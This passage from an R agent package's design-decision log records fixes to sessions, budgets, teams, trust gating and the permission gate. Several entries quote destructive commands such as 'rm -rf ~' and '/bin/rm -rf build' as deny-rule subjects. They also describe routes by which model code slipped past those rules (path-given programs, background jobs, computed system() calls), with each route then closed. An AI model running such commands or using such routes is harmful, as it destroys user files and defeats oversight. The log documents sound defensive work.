  thinking suffix the model lacks is announced with the level used (D-250)"; test-gptr-capture.R "an
  alias shadowed by a spec the argument accepts gets the message (D-250)"; test-gptr-gateway.R
  "System 1 arguments are refused on a conversational route (D-250)"; test-subagent-team.R "teams
  and fan-outs refuse System 1 arguments before any child starts (D-250)"; test-s1-route.R
  "uncertain = \"stop\" names the uncertain inputs and carries every answer (D-250)", "a factor
  answer keeps the call's meta, which its failure warning points to (D-250)", "a decision model
  refuses agents = and parallel = before any request (D-250)". Evidence: progress/fixes.md Task
  FIX-17.

## D-251 - P08 Cheat-sheet review: sessions (2026-10-22)
- Rule (tools-3): a name of a `peter()` call's `tools =` (`+`/`-` stripped) that names no tool of
  the session is `gptr_error_invalid_argument` naming the closest preset or tool (`utils::adist()`,
  case-insensitive, at most 2), when the prompt freezes (run options that carry the call, after
  `session_start` registered extension and MCP tools; no request is sent) and at a continuation
  (after the call's specs register). Was a `missing_tool` diagnostic, the name ignored. Names in
  settings `tools.enable`/`tools.disable` and in an agent definition's allowlist keep that
  diagnostic. Two presets in `tools =` are refused (the first won), at a continuation before its
  model or mode switches. A bare name adds, as `+name`.
- Rule (sessions-3): a continuation's `.opts$thinking` without `model =` switches the session's
  level through `kernel_model_switch()` (clamped; a `model_change` only when it changes; a router
  session keeps its model and takes the level), for this and later turns. Was validated and dropped.
- Rule (gateway-1): before a call's run records anything, `gateway_guards()` refuses a model it
  cannot reach: egress, replay, a decision-only model, a disabled provider and the preflight
  (`provider_ready()`, also `provider_stream()`'s backstop; an Ollama model is prepared through
  `model_prepare()`), a missing key (`provider_credential(register =
  FALSE)`). A continuation guards its target before its model, level, mode or tools change, after
  the call's extensions, plugins and rank-0 specs register (the checks read them: a `model =` spec,
  a provider an extension registers). `gateway_checks()` holds every other refusal before a turn
  starts too: a continuation's unknown tool name, two presets, `.opts$images` its model does not
  take, `background = TRUE` without later, an unknown `skills =` preload and, last, a secret-looking
  prompt the person declines to send (`"ask"`). A refusal there, or while the call registers (an
  unknown plugin name), or an interrupt before the turn starts undoes the registrations
  (`gateway_undo()`, `registry_session_undo()`) and the call's registry filters, which apply before
  the preload check, so a refused call keeps none; a refused new call keeps the previous
  `gptr_last()`. Was: those changed first, and key and provider refusals came at the first request,
  after the turn and its prompt were recorded (resent with the next prompt), and a refused call kept
  its registrations and filters; then (r3 to r4) a refusal while registering kept them, and the
  images, preload and prompt refusals came after the switch and `gptr_last()`. A router's choice
  keeps egress and replay only (`ready = FALSE`), and its request refuses the rest, as before (a
  keyless choice: `gptr_error_no_key`, no request). So does building a session (`.run = FALSE`, a
  `gptr_parallel()` member): `gptr_step()` and `gptr_wait()` check the rest before they start its
  run, and a member that cannot reach its model ends `error` (kept by `on_error = "return"`). A
  run's first request to its session's model prepares it as the guards do (`run_target()`;
  `model_prepare()` discovers an Ollama model only without current evidence), so a plain call,
  `gptr_step()`, `gptr_wait()` and a member each discover an Ollama model once, a member at its
  first request and with the discovered record (was, once building stopped preparing: a member
  refused for "no current discovery evidence"). A piped `.run = FALSE` call applies its model, mode
  and tools at once; a `gptr_step()` or `gptr_wait()` that then refuses leaves them, with no turn. A
  failure after a request (HTTP 4xx/5xx) keeps INFRA-04. A switch resolves the target as its session
  sees it (`model_canonical(strict = TRUE, session =)` through `run_model_resolve()`), so a piped
  `model =` provider spec and a later `.opts$thinking` on it switch (were
  `gptr_error_unknown_model`).
- Rule (sessions-4): a continuation without `envir =` of a session with no kept home whose
  `home_label` is a function frame (R2) informs once per session (`gptr_message_home_not_kept`) when
  `home_label(call$envir)` differs, naming both and `envir = new.env()`. Was silent. R2 and the
  IC-40 precedence are unchanged.
- Rule (sessions-5): a named context dot whose name (2+ characters) is a prefix of a `peter()`
  formal, or the formal plus `s`, and whose value fits it (character, plain list, function or spec;
  04 section 6.1) warns (`gptr_warning_partial_name`, naming each formal) from facts only, and stays
  context. Was silent (`mo = "plan"`).
- Rule (sessions-6): a failed reply with no content and no reported usage whose request was rejected
  (HTTP status
  >= 400) or never received (class `network` or `timeout_connect`) records
  > `usage_new(input = 0, output = 0)`, not
  estimated: cost 0 (NA for a model without prices), nothing toward token or cost budgets, still one
  request toward `turns`. Was the whole prompt's estimate at the catalog price (a refused connection
  to Opus: $0.0479 over 3 requests; a 401: $0.0080), which ended a run as `gptr_error_budget_*`
  instead of retrying. A partial reply, idle and first-byte timeouts and a success without usage
  keep the estimate; an overflow's `tokens` stays NA.
- Rule (sessions-8): a `budget_check()` hit carries `estimate` (the next request's estimated input
  tokens), and so do the `gptr.budget` entry, the `budget_exceeded` event and the condition. A token
  hit with used < budget reads "the next request (~3.9k tokens) would exceed the tokens budget of
  this call (9.0k; used 5.8k)", others "is reached (used X)", in the stop and the extend question
  alike. Was "(9.0k) is reached (used 5.8k)", even "(500) is reached (used 0)"; the question named
  no usage. After "Extend" the budgets are checked again (was: sent unchecked).
- Rule (sessions-10): a call's own cost limit (`opts$budget$cost`, not the settings default) that
  meets a request of unknown cost since its run started informs once
  (`gptr_message_budget_unpriced`, fields `budget`, `model`; once per team or fan-out pool): "The
  cost budget of this call ($0.0100) is not enforced: <provider/model> has no prices, so its cost is
  unknown; tokens and turns limits still apply." D-025 item 2 stands (unknown counts nothing; no
  fail closed). Was silent, the footer's "unknown cost" aside (Versa and Codex models,
  `gptr_provider()` without prices).
- Rule (sessions-11): a team or fan-out answers for itself once it has its own answer: `$text`
  (print, format, as.character, the notebook repr) is its `last_text` when set, else the joined
  reports or the named chr; `$value` is its own designated value when it has one, else the named
  list of the children's values. Was by kind alone, so `team |> peter("Reconcile ...")` kept showing
  the reports and child values. Rewinding resets `last_text` only.
- Rule (team-2): a team's joined reports say `(ended with status <status>)` under the heading of a
  member that did not end `idle`, as the `agent_reports` block does; until a team or fan-out has its
  own answer, `print()` and the notebook repr show each child's report under `### <name> (<model>)`,
  so a fan-out's too. A fan-out's `$text`, `format()` and `as.character()` stay the named chr, and
  `knit_print` still joins its answers without names. Was: a failed member's section empty, and a
  fan-out printed its answers one after another without names, leaving out a child without an
  answer.
- Rule (tools-2): a session frozen with the `readonly` preset keeps `read` and `r` outside plan
  mode; only Execute in the plan menu declares `edit` and `write` (`plan_execute()`). Was: P11's
  `agent_start` hook (`plan_on_agent_start()`, removed) declared them at every run outside plan
  mode, so `tools = readonly` was told "New tools are available from now on: edit, write." from its
  first request. `r` can still change files there.
- Rule (sessions-15): plan mode's allowlist (IC-54) also admits a `file_write` row whose risk is its
  path argument called directly (`cat("a\n")`, `writeLines()`, `dput()`, `write.table()` to the
  console) and a lookup of a literal function (`do.call(rbind, ...)`, `get("x")`; the function is
  checked as a call of its own), when the scan flags none of their calls. A path function used as a
  value (`lapply(1, cat, file = "x")`), whose arguments the scan cannot see, stays refused. Was:
  refused although `gptr_risk()` scores them 0 (GPT lost a turn to it).
- Rule (sessions-17): a command whose program is a literal path to a program gptr knows (`/bin/rm`,
  `./rm`, `C:\bin\rm.exe`; `.exe` stripped in any case, so `C:\bin\RM.EXE` reads as `RM`, and a bare
  `RM.EXE` as `rm`) is read as that program too, all its rows beside the level-3 `process` row, so
  deny and ask `sh:` (as written) and `category:` rules match it and `gptr_risk()` names its
  categories (`/usr/bin/git push`: network); levels are unchanged. Was: only its level-4 rows, so
  `r(sh:rm *)` and `r(category:file_delete)` missed `/bin/rm -rf build` in auto and yolo. An allow
  rule must cover the path row as well, so `r(sh:/bin/rm -rf*)`, the former `[a]lways` rule, no
  longer approves it, and such a call is offered no `[a]lways` rule.
- Rule (sessions-18): `peter$bg()` is classified as `peter$sh()` is: a literal command's rows plus a
  level-3 `process` row carrying the command text, so `sh:` rules match it and `[a]lways` offers
  `r(sh:rm -rf*)`; a computed command is the `dynamic` level-3 row. Was one `peter$bg` row at level
  3, which `r(sh:rm *)` never matched (the job ran in auto and yolo) and for which `[a]lways`
  offered `r(sh:peter$bg*)`; `peter$bg('rm -rf ~')` is 4.
- Rule (nested-1): a nested `peter$sh()` or `peter$bg()` call meets the `rules` policy with its
  actual command, read as the literal call (`peter$sh("rm -rf build")`), whatever its level: a deny
  rule refuses it, an ask rule asks through `perm_ask()` and offers no `[a]lways` rule (an answer
  would have stored an allow `sh`); allow rules are not applied there, and
  `gptr.unsafe_no_permissions` skips it. Was: re-checked only above the outer call's approved level
  and then as tool `sh`, which no `r(sh:)` rule matches, so `cmd = "rm -rf build"; peter$sh(cmd)`
  ran in auto and yolo under `r(sh:rm *)`.
- Open (nested-1): a computed command run through base `system()` or `system2()`
  (`cmd = paste("rm", "-rf", "build"); system(cmd)`) is one `dynamic` level-3 row that no `sh:` rule
  matches, so it still runs in auto and yolo under a deny `r(sh:rm *)`; only nested `peter$sh` and
  `peter$bg` calls are re-checked. The gate is advisory; `?gptr_security` names the limit. No code
  change. Status 2026-10-26: closed by D-262 (FIX-27): auto and yolo refuse such a call.
- Rule (sessions-22): the `gptr.frozen` entry records `mode`, the session's mode at the freeze
  (P07's and the fallback's), and a rebuild (`gptr_resume()`, console `/resume`, a replay cut) takes
  the last mode its active path records, a `gptr.frozen` `mode` or a `gptr.mode_change` `to` that is
  one of the five modes, else the `mode` setting. Was: the last `gptr.mode_change`, else the
  resuming process's setting, so a session started in `auto` came back `manual` (a script stopped at
  its first write) and one started in `plan` came back under a looser setting (`auto`: a write ran).
  A file that records no mode (written before) behaves as before.
- Contract-visible: 04 sections 6.1 `tools` and `.opts` rows, 6.1.2 (a refused call), 7.5
  `provider_ready()`, 7.6 `session_set_model()`; `?peter` `tools`, `.opts`, `.run` and refusals,
  `?gptr_wait`. 04 sections 2.2 messages, 5.1 `envir` accessor row, IC-40; `?peter` `envir`,
  `?session-accessors`. 04 sections 2.2 warnings, 6.1 and 6.1.5; `?peter` dots. 04 section 4.3
  `estimated` (message and row). 04 sections 4.6 `gptr.budget`, 7.6 `budget_check()`, 10.4
  `budget_exceeded`, IC-66. 04 sections 2.2 messages, 6.1 `budget` row, IC-66; `?peter` `budget`. 04
  sections 5.1 `text` and `value` rows, 6.5 `gptr_parallel()`, 03 section 4.1.6;
  `?session-accessors`, `?gptr_parallel`, vignette teams-and-background. 04 sections 5.1 `text` row
  and `print` method, 6.5 `gptr_map()`, 03 section 4.1.6; `?print.gptr_session`,
  `?session-accessors`, `?gptr_parallel`, the same vignette. 03 section 6.8 (the execute menu). 04
  IC-54 (the plan allowlist). `gptr_risk()`'s rows and categories of a program given by its path (no
  spec text describes them). 04 section 9.4 `bg` risk cell. 03 section 6.8.4, 04 section 7.6
  `dispatch_nested()`; `?gptr_security` (a computed `system()` command). 04 sections 4.6
  `gptr.frozen`, 6.5 `gptr_resume()`; `?gptr_sessions`.
- Tests: gptr-gateway "an unknown name in tools = is refused ...", "a continuation's .opts$thinking
  applies ...", "a call refused before its run changes neither ...", "every refusal before a turn
  starts undoes ...", "a call's filters notice comes with its first accepted call ...", "an
  interrupt before a turn starts ...", "a router's choice without a key stops the run ...", "a built
  session needs no key until a run starts it ...", "a call, gptr_step() and a parallel member each
  discover an Ollama model once ...", "a continuation switches to a provider spec that only its
  session knows ...", "a continuation of a session that kept no workspace ...", "a named dot that
  abbreviates an argument ..."; prompt-sections "the tool array skips unavailable and missing tools
  ..."; agent-run "a request rejected or never received costs nothing ...", "a reported usage keeps
  its unknown counts ...", "an overflow condition carries the provider's prompt count ...", "an
  extended token budget is checked again ..."; session-budget "a token budget the next request would
  exceed says so ...", "a call's own cost limit says once that an unknown cost counts nothing ...",
  "peter() with a cost limit on a model without prices ..."; subagent-team "NS-6: a team through
  peter() ...", "a continued gptr_parallel() team or fan-out answers ...", "printing a team or
  fan-out shows each child under its name ..."; perm-plan "a readonly session keeps read and r
  outside plan mode ...", "plan mode runs console output such as cat() ..."; perm-classify "the
  plan-mode allowlist admits only known read-only calls (IC-54)"; perm-rules "sh: and category:
  rules see a program given by its path", "sh: rules read the command of a background job";
  perm-classify "G5's 46 polyglot calls ..."; perm-gate "a deny rule stops a program given by its
  path or in a background job ...", "deny and ask rules see the command a nested sh or bg call
  computes ..."; session-store "a rebuilt session keeps the mode it ran with". Evidence:
  progress/fixes.md Task FIX-18.

## D-252 - FIX-19 Cheat-sheet review: orchestration (2026-10-22)
- Rule (ws-1): the `<workspace>` block of an overlay home (a team member, fan-out child, nested
  `peter()` from model code, `gptr_fork(envir = "overlay")`) lists what its code reads.
  `env_view_snapshot()` takes the overlay's own rows, then each lower overlay's and the first other
  environment's (the walk of `binding_env()`), a nearer binding shadowing a farther; `objects`
  counts them all, and the first line is `Reads fall through to globalenv;
  assignments stay here.` (`<environment>` for another base), which also says why `ls()` is empty
  there. `<workspace_changes>` and the `agent_end` and `session_tree` baselines use the same view,
  so inherited objects are never reported as added or removed. Formerly every member was told
  `objects="0"` `(no objects)` while `summary(fit)` worked in it.
- Rule (sessions-20): an overlay isolates bindings only; data.table `:=`/`set*()`, environment and
  R6 field writes, `<<-` and `assign(envir =)` change the source's objects (`gptr_fork()` doc,
  interactive-console vignette). The evaluator diffs `env_view_snapshot(sizes = FALSE)` (new column
  `own`), so such a change is `modified`, an alias (`e$f = 1` binds the source's `e` in the overlay)
  is not `added`, and a modified row whose old binding was not `own` and whose new binding is not
  `own` or shares that object reads `(in the source workspace)`; a rebinding (`k = 5`) and an `rm()`
  that un-shadows a source binding stay unmarked. Formerly `e` was added and nothing else.
- Rule (guard-1): `eval_guard(exprs, envir = NULL)`; `eval_r()` passes its `envir`. `q` or `quit`
  used as a value passes when, looked up from `envir` as R looks up a value (its parents in order),
  it is bound to data: not a function, and not a promise or active binding (never forced). Calls
  (`q()`, `base::q`, `do.call("q")`) and `q` passed directly as the function argument of `do.call()`
  and of every base function that applies `match.fun()` to one (`sapply(x, q)`, `Negate(q)`,
  `sweep(m, 1, s, q)`, which resolve to `base::q`; a test scans base) stay refused whatever is
  bound; so do that argument as a string, `Vectorize("q")` (its `formals()` looks the name up) and
  any string argument of P09's 18 indirect calls (`get("q")`). `.S3method("edit", ...)`,
  `Vectorize(f, "de")`, `Vectorize(q)` and `Recall(q)` pass, as none looks a blocked function up; a
  `q` that reaches such a function through `...` (`sapply(x, lapply, q)`) is not checked. Formerly
  `summary(q)` on the user's quantile vector was refused as quitting R (finding 25). The plan named
  `binding_env()`; it is an L3 function and not R's lookup.
- Rule (team-1): a team, fan-out or `gptr_parallel()` team whose children did not all end idle takes
  the first such child's status and stored condition, `$reason`
  `"k of n sub-agents did not finish: a (blocked), ..."`, and the same status and reason in its
  `agent_end`; `agents =` and `parallel =` re-signal that condition with the container as `$session`
  when no child ended idle (`subagent_settle_container()`, `subagent_signal()`). `on_error` is
  unchanged. Formerly the container stayed `idle` and silent while its `agent_end` said `error`. The
  plan named `gateway_signal()`, an L6 function L4 may not call; every signalled status stores its
  condition.
- Rule (team-4): settling a container appends a `gptr.container_end` entry `{status}` after its last
  message. At resume and in `gptr_sessions()` the last message or `gptr.container_end` decides: idle
  when it is a final answer or an idle end, else `interrupted` (as a stored blocked chat); a later
  synthesis turn decides by itself. A listed row with no answer naming the model takes it as
  `rebuild_model()` does (`model_change`, `gptr.frozen`). Formerly every settled team or fan-out
  listed and resumed `interrupted` with model NA, while the live object was idle.
- Rule (bg-1): a waiting background session's resumed run has a user steer as its input
  (`run_start()`'s, so steers piped in meanwhile join it and queued follow-ups, re-queued ones among
  them, come when it would stop): "I am at the console now. Repeat the call that could not be
  approved (<summary>) with the same input; I will be asked to approve it.", or "I am at the console
  now; ask again." for a question. Only the sweep's `bg_resume()` starts it: `sdk_check()` starts
  nothing for a `waiting` session, so a message piped in meanwhile waits for that run, and
  `gptr_step()` leaves the session waiting (`gptr_wait()` continues it). A `ui` record's
  `permission()` denial may carry `how = chr(1)`, kept by `ui_answer_norm()` for a denial only and
  used by `perm_ask()` as the denial text's last sentence; the idle-tick wrapper's is "Nothing ran
  and nobody declined." (the pending text already says to repeat the call). Formerly the run resumed
  on the stale "Permission denied ... Explain what you need or choose another approach." and GPT
  ended without asking in 7 of 8 runs.
- Rule (gate-hint): the `how_to_allow` (and message) of a call nobody can approve starts
  `Mode "<m>" comes from
  <where>.` while the run keeps the mode the gateway recorded in a top-level call's
  `opts$mode_from`: "this call's mode argument", "the session this call continues", or the
  `settings_layered("mode")` layer holding it ("the package default", "your user settings",
  ".gptr/settings.json", "options(gptr.mode)", "this R session's settings"); while knitting it ends
  "... or a permission rule (gptr_permissions()); knitting cannot ask." in place of ", or run
  interactively.". The `ask_human` text and `gateway_signal()`'s fallback are unchanged. Formerly
  the hint named no layer (a `gptr_init()` project's `manual` overrode a user `auto` unseen) and
  told a knitting user to run interactively. The gateway records the origin because `perm_ask()`
  (L2) may not call `settings_layered()` (L6).
- Rule (tpl-1): the service `templates.sync` (P17, owned by `builtin:prompts`) is the
  `session_start` hook's `plugins_sync()` then `template_sync()`; the console calls it at `/help`,
  at a `/` completion and before it calls a command name unknown, then looks again. Formerly no
  template command (project, user, `/review`, `/explain`) existed until a session had started, so
  `/check` as the console's first input was "Unknown command", and a template saved later waited for
  the next session start.
- Rule (tpl-2): the trust question, or without a human the untrusted notice, covers every project
  location gptr reads under trust. `trust_resources_present()` counts the trust-gated files,
  `AGENTS.md`, `AGENTS.override.md`, `CLAUDE.md`, `CLAUDE.local.md`, `.gptr/vignette.Rmd`, the
  directories `.gptr/{skills,prompts,agents}`, `.agents/skills`, `.claude/{skills,agents}`,
  `.codex/agents`, `.pi/agents`, and the relative `skills.paths` entries of the settings skill
  discovery reads (no trust is resolved, so it cannot recurse). The question of `trust_resolve()`
  and `gptr_init()` is `Trust this project (its settings, skills, prompt templates, agent files,
  extensions and MCP servers)?`; `?gptr_trust` lists project skills and prompt templates. Formerly a
  project whose only resource was `.gptr/prompts` (or `.claude/skills`, `.agents/skills`, a
  non-`.gptr` agent folder, `AGENTS.override.md` or `CLAUDE.local.md`) got neither, and its
  templates or skills were dropped unannounced. The plan's list lacked `.gptr/vignette.Rmd` (an
  instruction file whose authority follows trust) and read `skills.paths` from the two files only.
- Rule (sessions-23): reading `gptr_trust(path)` gives `NA` for a recorded `TRUE` whose fingerprint
  no longer matches (`trust_holds()$record`), as the run treats it: undecided, asked again (IC-52).
  A recorded `FALSE` stays `FALSE`; the write and its invisible previous value are unchanged.
  Formerly the read said `TRUE` while the run printed the untrusted notice and dropped the changed
  `SYSTEM.md` (finding 52).
- Rule (ident-1): an identifier argument written as a binary `-` whose leaves are names or numbers
  (`skills = high-performance-r`, `model = claude-opus-4-6`) is refused before any evaluation with
  `gptr_error_invalid_identifier` "`high-performance-r` reads as subtraction; quote the name:
  skills = "high-performance-r"." (`ident_hyphen_name()`); unary `+name`/`-name` is unchanged.
  Formerly the alias mask evaluated it and base R's "object 'high' not found" escaped, or with
  numbers bound to the pieces the error suggested the quoted name "high - performance - r" (finding
  112).
- Rule (mcp-trusted): the `trusted` column of `gptr_mcp()` is the server spec's `trusted` (section
  11.7: a user `mcp.json` entry marked `"trusted": true`, whose `readOnlyHint` lowers tool risk);
  project trust is status `untrusted`. Formerly the column was `TRUE` for every startable server,
  opposite the spec's value (finding 105).
- Rule (art-1): `peter$app(launch = NULL)`, both forms, launches when `gptr_has_human()`; when it
  does not, the handle's `checks$messages` (and so the tool result) add
  `not launched: nobody is at an interactive console, so
  vNNN was saved without starting it; pass launch = TRUE ...`. Formerly the default was base
  `interactive()`, deaf to `gptr.interactive`, and the bare `(stopped)` led models in Rscript to
  build a second version (finding 56).
- Rule (art-2): without `.gptr/` the `<environment>` line is
  `Artifacts: <path_norm(tempdir()/gptr/artifacts)>
  (temporary: deleted when R exits; cite this full path; gptr_init() keeps artifacts)`, and
  `peter$app()` sends the `notice` "Artifact <id> is in a temporary workspace (<path>) that is
  deleted when R exits; run gptr_init() to keep artifacts." once per process. Formerly the bare
  temporary path led models to cite a relative `artifacts/<id>/app.R` that does not exist, and
  nobody learnt the app would vanish at exit (finding 48).
- Rule (reg-1): `gptr_register()` of a `first`-resolving kind adds the new record, then removes the
  earlier process-level `user` records of that `(kind, name)` with a `replaced` diagnostic and the
  `notice` "Replaced your earlier <kind> '<name>'."; a spec that fails validation leaves the old
  one, the old handle returns `FALSE`, and `all` kinds (hooks, policies) keep both. Formerly the
  first registration stayed active and the new one silently `overridden`, so a re-registered
  provider kept sending to its old `base_url` and a re-registered tool kept its old `fun` (findings
  38, 31).
- Contract-visible: 03 section 4.1.3 and 04 section 6.1.3 (identifier table, ident-1), 03
  sections 4.3 (fork), 5.1 (resume status), 6.2 (background asks), 6.10 (trust gates, tpl-2), 6.12
  (also the guard), 6.17 (templates), 6.18 and 7.5 `<workspace>`; 04 section 4.6
  (`gptr.container_end`), `gptr_fork(envir)`, `gptr_resume()`, `gptr_init()` and `gptr_trust()`
  (tpl-2; its read, sessions-23), `gptr_register()` and section 10.1 ties (reg-1; also 03
  section 4.3), sections 5.12 `gptr_mcp_servers` `trusted` (mcp-trusted), 9.4 `app` (art-1; also 03
  section 4.2), 03 sections 5.7 (temporary root, art-2), 6.1.2 and `gptr_parallel()` (team-1), 7.0
  and 7.17 `templates.sync` (tpl-1), 7.6 `opts$mode_from` and `perm_check()` (gate-hint), 7.9
  `env_view_snapshot()` and `eval_guard()`, 6.5 `gptr_step()` and 7.21 (bg-1), 10.2 row 22 (`how`),
  15.7, IC-52 (when the trust question is asked), IC-57; `?gptr-background`, `?gptr_trust`.
- Tests: env-snapshot "an overlay's workspace lists the objects it reads through to"; subagent-team
  "team members and fan-out children are shown the caller's objects"; copy-eval (an overlay of a
  function frame); session-object "a fork's change report names the source objects its code changed
  in place"; eval-guard "q bound to data where the code runs ...", "q bound to data is refused where
  a base function looks it up ...", "the function-argument table names every base function ...",
  "model code reads a q bound to data ..."; subagent-team "a team or fan-out takes a failed member's
  status ...", injection-e2e "a worker's forwarded permission request ..."; session-store "a settled
  team or fan-out lists and resumes idle ..."; agent-background "a resumed session is told the user
  can now approve the call", "... whose ask tool was blocked is told to ask again", "a message piped
  into a waiting session is delivered with the console note", "a follow-up queued while a session
  waits comes after its resumed turn"; console-ui "a denial keeps the UI's how ..."; agent-dispatch
  "a blocked call's hint names where its mode came from"; console-commands "template commands exist
  before the first prompt ...", "a template command is the console's first input (end to end)";
  console-completion "/ completes the project's template commands before the first prompt (D-252)";
  gptr-config "a project whose only resource is prompt templates gets the trust notice", "a trusted
  prompts-only project registers its templates", "every project skill, agent and instruction
  location counts ...", "a relative skills.paths directory counts, and the question names skills",
  "a changed trust-gated file makes the project untrusted again"; gptr-capture "a bare hyphenated
  name is refused with its quoted form"; mcp-config "gptr_mcp()'s trusted is the spec's ...";
  artifact-app "peter$app() launches by default only at the console ...", "an artifact in a
  temporary workspace is announced once"; prompt-context "the Artifacts line says a workspace
  without .gptr/ is temporary"; ext-registry "gptr_register() of the same kind and name again
  replaces your earlier record". Evidence: progress/fixes.md Task FIX-19 ws-1, sessions-20, guard-1,
  guard-1b, team-1, team-4, bg-1, gate-hint, tpl-1, tpl-2, sessions-23, ident-1, mcp-trusted, art-1,
  art-2, reg-1.

## D-253 - FIX-20 Console review fixes (2026-10-25)
- Rule (R03, R05): after `/fork`, `/env` and the banner's objects line list what the fork reads: the
  overlay's names, then each lower environment's (`console_env_names()`, the walk of
  `env_view_snapshot()`, D-252), each described where it is bound. `/env` filters by a literal
  substring, so `/help` and the console vignette say `/env [text]`.
- Rule (R04): `/context` labels the ledger's total `total (est.)`: it is gptr's estimate of what it
  sent, while the `context left` row under it comes from the counts the provider reported.
- Rule (R10): outside a run, where a person can answer (`gptr_can_prompt()`) and with no document or
  `gptr_doc()` binding, the `doc.site` service gives the console transcript the project remembers
  (never a new one), so `/doc` and `/status` name the file the next console call records into.
  In-run callers and callers nobody can answer are unchanged.
- Rule (R12, R13): `gptr_rewind()` keeps the skills the undone prompt preloaded (its `skill_content`
  blocks) as `s$last_rewind$skills`, and `/retry` preloads them again with the prompt, as `/skill:`
  does.
- Rule (R16): the `<r_session>` line is
  `- system() and system2() children read the user's terminal and you do not
  see their output: use peter$sh() instead.` (same 27 o200k tokens; the static prefixes are
  unchanged), and `?peter` says the same. Amends D-216, whose line named
  `system2(..., stdin = nullfile())`, a form whose output the model never sees (a child's fd 1
  bypasses `sink()`).
- Rule (R17, R19, R31): the pause menu's `[b]` row names `!!gptr::gptr_wait(gptr::gptr_last())` only
  while a console REPL is on the stack (`console_repl_find()`), else the call without `!!`: at R's
  prompt `!!x` is a double negation, so the wait ran to its end and `!` failed on the session.
  Amends D-243.
- Rule (R30): the pause menu takes an interrupt that arrives in its first 50 ms
  (`tryCatch(Sys.sleep(0.05))` before it reads), as one Esc in RStudio sets R's interrupt flag
  twice; a second Ctrl-C a person presses still aborts.
- Rule (R20): a new transcript starts with the replay note and `library(gptr)` whatever its first
  recorded line, then per session a blank line and the header, as IC-49 says; a transcript opened by
  a prompt had the header first.
- Rule (R22, R33): `/exit` no longer dispatches `session_shutdown` (reason `"exit"` is gone) for a
  session the console created: the returned session is the caller's, like an API or piped-in one,
  and keeps its rank-0 records (a provider object as `model =`, `tools =`, `agents =`, `plugins =`)
  and its CLI child, plugins and checkpoints until it is collected or the package unloads.
  Supersedes P14's `session_shutdown` with `reason = "exit"` (its events line and the Task 7 text),
  ambiguity 5 and the rejection of review item 15.
- Rule (R25, R26): the @files of one prompt share the `user_files` budget (about 2,000 tokens, one
  constant `console_files_budget`), filled in order by `repl_mentions()` as it builds their blocks:
  a file cut to the room left is `truncated="true"` and said `first <n> lines`, one with no room is
  `<file path=... omitted="true"/>` and said `not attached, over the size limit`. Formerly the line
  said 40 lines for each and the send dropped later files whole, unmarked. `?peter` and the console
  vignette say so.
- Rule (R32): `gptr_init()` asks the trust question only when no recorded or in-process trust holds
  for the project (`trust_holds()`), as `trust_resolve()` does; a recorded No, an undecided project
  and a lapsed trust are asked as before. Formerly every init asked and Enter's default No replaced
  a recorded TRUE.
- Contract-visible: 04 sections 5.1 `last_rewind` (R12), 6.2 `gptr_init()` (R32), 7.0 `doc.site`
  (R10), 7.14 `with_interrupt_policy()` (R30), 10.4 `session_shutdown` reasons and emitters (R22),
  11.5 transcript row (R20), 15.10 IC-76 (R19) and IC-77 (R04); 03 sections 7.3 `<r_session>` (R16)
  and 10.1 step 9 (R22); P14 (R22); `?peter` (R16, R25), `?gptr_rewind` (R12), `?gptr_init` (R32),
  `/help` and vignette("interactive-console") (R03, R25).
- Tests: test-console-commands.R "/env and the banner in a fork list what the fork reads, a nearer
  binding shadowing", "/cost, /context, /fork and /resume work on a session that ran", "/doc and
  /status name the console transcript the project remembers", "/retry preloads the undone prompt's
  skills again, and none of a later prompt"; test-prompt-text.R "r_session runs programs with
  peter$sh(), not system() or system2()", test-northstar.R and fixtures/bench/prefix-baseline.json;
  test-console-interrupt.R "[b]ackground hands a foreground run to bg.register (P21) and resumes",
  "an interrupt right behind the first still opens the pause menu (RStudio's Esc)";
  test-doc-formats.R "console transcripts record the first prompt as an assignment ...";
  test-console-repl.R "a session the console created stays the caller's after /exit, with its
  specs", "the @files of a prompt share the user_files budget, and the line under it says so";
  test-gptr-config.R "gptr_init() does not ask about trust again while a trust decision holds".
  Evidence: progress/fixes.md Task FIX-20 R03, R04, R10, R12, R16, R17, R19, R20, R22, R25, R30,
  R32.

## D-254 - CI-97 HTTP streams check the abort before each unit and the body's end (2026-10-25)
- Rule: P05's glue rule "A reactor task watches `opts$signal$aborted`" gains D-018 item 4's check:
  `stream_http()` runs `stream_over()` before each body chunk, each unit it pushes and the body's
  end. An abort set during an event (the caller's `emit()`, a hook) ends the stream before the input
  the reactor delivers in the same iteration reaches the normaliser: the partial message holds what
  was emitted before the flag, and a body ending in that iteration ends `aborted`, not `stop`.
  Formerly only the watch task checked, after every delivery of the iteration.
- Amended by FIX-26 (2026-10-26): `stream_emit()` runs `stream_over()` after each event of an HTTP
  stream, which covers the check before each unit, and the transfer's failure runs it first, as its
  end does. An abort set during one event of a unit (an SSE event, a whole `stream = "raw"` chunk)
  ends the stream before the unit's next event, so a unit that also holds the end no longer ends
  `stop`, and a failure delivered after the flag ends `aborted`, not `error`.
- Contract-visible: none.
- Tests: test-provider-registry.R "an abort flag ends the stream before the next event, unit, end or
  failure"; test-provider-anthropic.R "end to end on the mock server: streaming, retry and abort
  (skip on CRAN)". Evidence: progress/fixes.md Task CI-97, FIX-26.

## D-255 - FIX-22 A replayed script runs its own turn equal to a recorded steer (2026-10-26)
- Rule: a replayed block's `## Steer:` and `## Follow-up:` texts take back the equal items already
  queued, as before, and stay the session's notes, in place of an earlier block's, only when the
  block's call returns before its run ends (`background = TRUE` or `.run = FALSE`); `gptr_wait()` or
  `gptr_step(turns = Inf)` on the session clears them, as a live run does, and a step of fewer turns
  keeps them. A script can steer only a run it left going, so after any other replayed block, or
  once it waited the run out, a pipe or `gptr_steer()` with an equal text is the script's own: a new
  turn runs and is recorded, a steer is queued for the next run. Formerly every replayed block kept
  its notes, keyed by block, until a live run, so a new `s |> peter("<text>")` turn equal to a steer
  the script did not send (the pause menu's, the console's) was skipped with the notice "A steer
  this script sends is already recorded...". Amends D-249 (steer-doc-5, steer-doc-5b).
- Contract-visible: 04 section 15.4 IC-55.
- Tests: test-doc-replay.R "a replayed script runs its own turn whose text a block recorded as a
  steer", "replaying a stepped script does not send a steer sent between its steps again";
  test-session-object.R "a replayed block's notes take back queued items with one withdraw each
  (D-242)" (`replay_notes_add(s, doc)`). Evidence: progress/fixes.md FIX-22.

## D-257 - FIX-24 A replayed block's objects hold no part of the document (2026-10-26)
- Rule: `gptr_source()` evaluates a top-level expression that names `peter()` (`all.names()`) with
  the document's srcrefs, which locate its calls (contract 7.15), and every other expression from a
  parse with `keep.source = FALSE`. The closures, `function` calls and calls captured with
  `sys.call()` that those expressions make (a replayed block's code, the user's own code) have no
